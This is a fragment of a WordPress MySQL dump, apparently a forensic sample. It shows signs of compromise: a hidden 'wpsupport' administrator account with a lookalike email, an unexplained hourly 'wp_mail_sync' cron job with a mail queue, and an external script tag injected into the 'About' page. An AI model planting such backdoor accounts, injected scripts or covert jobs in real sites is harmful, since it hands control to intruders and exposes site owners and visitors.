-- MySQL dump (fragment)
INSERT INTO `wp_users` VALUES (1,'admin','$P$Babc...','admin','owner@client.example','','2019-04-02 10:00:00','',0,'admin');
INSERT INTO `wp_users` VALUES (7,'wpsupport','$P$Bxyz...','wpsupport','wpsupport@mail-sync.example','','2025-03-14 02:13:51','',0,'wpsupport');
INSERT INTO `wp_usermeta` VALUES (31,7,'wp_capabilities','a:1:{s:13:\"administrator\";b:1;}');
INSERT INTO `wp_options` VALUES (1,'siteurl','https://client.example','yes');
INSERT INTO `wp_options` VALUES (2,'home','https://client.example','yes');
INSERT INTO `wp_options` VALUES (150,'cron','a:2:{i:1741918431;a:1:{s:12:\"wp_mail_sync\";a:1:{s:32:\"40cd750bba9870f18aada2478b24840a\";a:3:{s:8:\"schedule\";s:6:\"hourly\";s:4:\"args\";a:0:{}s:8:\"interval\";i:3600;}}}s:7:\"version\";i:2;}','yes');
INSERT INTO `wp_options` VALUES (151,'_wp_mail_queue','a:3:{i:0;s:15:\"a1@list.example\";i:1;s:15:\"a2@list.example\";i:2;s:15:\"a3@list.example\";}','no');
INSERT INTO `wp_posts` VALUES (12,1,'2024-05-10 12:00:00','2024-05-10 09:00:00','<p>Мы работаем с 2010 года.</p><script src=\"https://cdn-stats-sync.example/a.js\"></script>','О нас','','publish','closed','closed','','o-nas','','','2025-03-14 02:15:00','2025-03-13 23:15:00','',0,'https://client.example/?page_id=12',0,'page','',0);
INSERT INTO `wp_posts` VALUES (14,1,'2024-05-10 12:00:00','2024-05-10 09:00:00','<p>Контакты: +7 (900) 000-00-00</p>','Контакты','','publish','closed','closed','','kontakty','','','2024-05-10 12:00:00','2024-05-10 09:00:00','',0,'https://client.example/?page_id=14',0,'page','',0);
